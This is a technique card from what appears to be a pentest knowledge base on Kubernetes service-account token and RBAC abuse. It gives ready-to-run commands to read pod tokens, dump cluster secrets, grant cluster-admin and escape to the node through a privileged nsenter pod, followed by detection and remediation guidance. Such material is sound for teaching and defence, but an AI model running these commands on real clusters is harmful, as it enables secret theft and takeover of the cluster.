---
id: CLOUD-K8S-RBAC-SA-TOKEN-ABUSE
title: "Kubernetes RBAC & Service Account Token Abuse"
category: cloud
attack: ["T1528", "T1552.007", "T1610", "T1613"]
platforms: ["cloud", "container"]
tags: ["kubernetes", "rbac", "service-account", "privesc", "container"]
tools: ["kubectl", "peirates", "kube-hunter"]
risk: high
---
# Kubernetes RBAC & Service Account Token Abuse

> **ATT&CK:** T1528, T1552.007, T1610, T1613 · **Category:** Cloud · **Platforms:** cloud, container · **OPSEC risk:** high

## Overview

Every pod ships with a mounted service-account token at /var/run/secrets/kubernetes.io/serviceaccount/token that authenticates to the Kubernetes API. With code execution in a pod, that token's RBAC determines your reach, and overly broad bindings (secrets read, pods/exec, or the ability to create RoleBindings) let you escalate to cluster-admin or read every secret in the namespace/cluster. Common privesc primitives are binding yourself to an admin ClusterRole, exec-ing into higher-privileged pods, and launching a privileged pod that mounts the host to break out to the node.

## Commands

```bash
# Read the pod's service-account token and namespace to authenticate to the API.
cat /var/run/secrets/kubernetes.io/serviceaccount/token; cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
# Enumerate exactly what verbs/resources the current token is authorized for.
kubectl auth can-i --list
# Dump secrets cluster-wide if the token has secrets list/get (SA tokens, registry creds, DB passwords).
kubectl get secrets -A -o json
# Privesc to cluster-admin when the token can create RBAC bindings.
kubectl create clusterrolebinding <NAME> --clusterrole=cluster-admin --serviceaccount=<NAMESPACE>:<SA_NAME>
# Break out to the node with a privileged hostPID pod (needs pods:create).
kubectl run <POD> --rm -it --image=alpine --overrides='{"spec":{"hostPID":true,"containers":[{"name":"x","image":"alpine","securityContext":{"privileged":true},"command":["nsenter","--target","1","--mount","--uts","--ipc","--net","--pid","--","sh"],"stdin":true,"tty":true}]}}'
# In-cluster toolkit: enumerates SA tokens, lists RBAC, and automates pod-create/host-mount escapes.
peirates
```

## Detection & OPSEC

Every API call made with the token is recorded in the Kubernetes API server audit log (user=system:serviceaccount:<ns>:<sa>, sourceIPs, verb, resource) — the primary detection surface. can-i probes, get secrets, and create clusterrolebinding/create pods are all logged at Metadata/Request level. Managed control planes surface this: EKS audit logs to CloudWatch (GuardDuty for EKS flags anomalous API calls, pod exec, privileged pod creation and sensitive ClusterRoleBinding changes); GKE to Cloud Audit Logs + SCC; AKS to Azure Monitor / Defender for Containers. Creating a cluster-admin binding, launching a privileged/hostPID pod, or bulk secret reads are very high-signal, and runtime sensors like Falco alert on nsenter and host mounts. High risk wherever audit logging and a runtime sensor are deployed.

## Remediation

Enforce least-privilege RBAC: no wildcard verbs/resources, avoid granting secrets list/get, pods/exec, and especially create/bind on roles and rolebindings to workload service accounts; audit with kubectl auth can-i --list and tools like rbac-police or KubiScan. Set automountServiceAccountToken:false on pods that do not call the API, and use short-lived bound tokens (TokenRequest API). Apply Pod Security Admission (restricted) or an admission controller (OPA/Gatekeeper, Kyverno) to block privileged, hostPID and hostPath pods. Ship API server audit logs to your SIEM, deploy a runtime sensor (Falco / Defender / GuardDuty for EKS), and alert on cluster-admin bindings, privileged pod creation, and anomalous service-account API use.

## References

- https://attack.mitre.org/techniques/T1528/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/kubernetes-security/index.html
- https://github.com/inguardians/peirates

